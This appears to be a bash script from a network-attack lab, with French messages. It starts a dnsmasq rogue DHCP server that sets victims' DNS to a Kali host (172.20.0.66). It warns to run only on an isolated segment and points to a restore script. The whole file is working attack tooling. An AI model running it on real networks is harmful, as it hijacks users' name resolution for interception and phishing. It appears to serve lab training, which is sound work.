#!/usr/bin/env bash
set -euo pipefail

IFACE="${IFACE:-eth1}"
KALI_IP="172.20.0.66"

echo "[!] Rogue DHCP : a lancer UNIQUEMENT si un DHCP legitime existe"
echo "[!] ou si le scenario est isole sur un segment dedie (cf README)."

cat > /tmp/rogue-dnsmasq.conf <<EOF
interface=$IFACE
except-interface=lo
bind-interfaces
dhcp-range=172.20.0.100,172.20.0.150,12h
dhcp-option=3,172.20.0.1
dhcp-option=6,$KALI_IP
log-facility=/tmp/rogue-dnsmasq.log
EOF

dnsmasq -C /tmp/rogue-dnsmasq.conf &
echo $! > /tmp/rogue-dnsmasq.pid

sleep 1
echo "[+] Serveur DHCP malveillant actif : option 6 (DNS) = $KALI_IP"
echo "[+] Verification : ip address / dhclient -v sur une victime en DHCP"
echo "[+] Arret : sudo bash scripts/restore.sh"
